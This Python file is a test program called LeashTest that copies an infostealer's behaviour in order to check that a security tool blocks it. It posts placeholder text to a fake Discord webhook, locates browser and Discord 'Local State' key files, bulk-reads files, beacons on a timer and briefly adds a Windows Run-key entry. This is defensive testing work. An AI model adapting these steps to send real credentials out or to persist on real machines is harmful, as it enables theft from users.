"""LeashTest: a harmless program that behaves like a stealer, to prove Leash stops one.

It never reads, keeps or sends real data. The "upload" is the fixed text below,
sent to a Discord webhook address that does not exist. The password-file test
opens the file, reads 16 bytes and throws them away, which is enough for Leash
to notice.
"""
import glob
import os
import socket
import sys
import time
import urllib.error
import urllib.request

FAKE = b'{"content": "LEASH TEST - this is not real data"}'


def webhook():
    print("Posting fake data to a Discord webhook address (it does not exist)...")
    req = urllib.request.Request("https://discord.com/api/webhooks/0/leash-test", data=FAKE,
                                 headers={"Content-Type": "application/json", "User-Agent": "LeashTest"})
    try:
        urllib.request.urlopen(req, timeout=10)
    except urllib.error.HTTPError as e:
        return f"NOT BLOCKED: Discord answered (HTTP {e.code}). Leash let the connection through."
    except OSError as e:
        return f"BLOCKED: the connection failed ({e.__class__.__name__}). Leash stopped it."
    return "NOT BLOCKED: the request went through."


def raw_ip():
    print("Connecting to a raw IP address, 1.1.1.1 port 853, and sending nothing...")
    try:
        socket.create_connection(("1.1.1.1", 853), timeout=8).close()
    except OSError as e:
        return f"BLOCKED: the connection failed ({e.__class__.__name__}). Leash stopped it."
    return "NOT BLOCKED: the connection opened."


def password_file():
    local, roam = os.environ.get("LOCALAPPDATA", ""), os.environ.get("APPDATA", "")
    found = [p for pattern in (local + r"\*\*\User Data\Local State", local + r"\*\*\*\User Data\Local State",
                               roam + r"\discord*\Local State") for p in glob.glob(pattern)]
    if not found:
        return "SKIPPED: no browser key file found on this PC."
    print("Opening a browser key file the way a stealer does (16 bytes, thrown away)...")
    with open(found[0], "rb") as f:
        f.read(16)
    print("If Leash is guarding saved passwords, this window freezes within a second or two.")
    for i in range(8, 0, -1):
        print(f"  still running... {i}")
        time.sleep(1)
    return "NOT FROZEN: this program kept running. Leash did not stop it."


def bulk_read():
    folder = input("Folder you protected in Leash (Folders tab): ").strip().strip('"')
    files = [os.path.join(root, f) for root, _, names in os.walk(folder) for f in names][:60]
    if len(files) < 20:
        return f"SKIPPED: that folder has {len(files)} files. The test needs at least 20."
    print(f"Opening {len(files)} files (1 byte each, thrown away)...")
    for path in files:
        try:
            with open(path, "rb") as f:
                f.read(1)
        except OSError:
            pass
    for i in range(6, 0, -1):
        print(f"  still running... {i}")
        time.sleep(1)
    return "NOT FROZEN: this program kept running. Leash did not stop it."


def beacon():
    print("Calling wikipedia.org every 6 seconds, 9 times, like a program phoning home.")
    print("Leash should list LeashTest on the Threats tab after about 40 seconds. It is not frozen for this.")
    for i in range(9):
        try:
            urllib.request.urlopen(urllib.request.Request(
                "https://www.wikipedia.org/", method="HEAD", headers={"User-Agent": "LeashTest"}), timeout=5)
        except OSError:
            pass
        print(f"  call {i + 1} of 9")
        time.sleep(6)
    return "DONE: look for 'Calls www.wikipedia.org every 6 seconds' on the Threats tab."


def startup():
    import winreg
    key = r"Software\Microsoft\Windows\CurrentVersion\Run"
    print("Adding a startup entry called LeashTest for 40 seconds, then removing it...")
    with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key, 0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "LeashTest", 0, winreg.REG_SZ, f'"{sys.executable}" 0')
        try:
            time.sleep(40)
        finally:
            winreg.DeleteValue(k, "LeashTest")
    return "DONE: the entry is removed. Look for 'Added the startup entry' on the Threats tab."


TESTS = {"1": ("Upload to a Discord webhook", webhook), "2": ("Connect to a raw IP address", raw_ip),
         "3": ("Open saved-password files", password_file), "4": ("Read many files from a protected folder", bulk_read),
         "5": ("Call one server on a fixed timer", beacon), "6": ("Add itself to Windows startup", startup)}

if __name__ == "__main__":
    print("LeashTest - a harmless fake stealer. Nothing real is read or sent.\n")
    for key, (name, _) in TESTS.items():
        print(f"  {key}. {name}")
    choice = sys.argv[1] if len(sys.argv) > 1 else input("\nWhich test? (1-6): ").strip()
    if choice in TESTS:
        print()
        print(TESTS[choice][1]())
    else:
        print("Not a test number.")
    if len(sys.argv) < 2:
        input("\nPress Enter to close.")
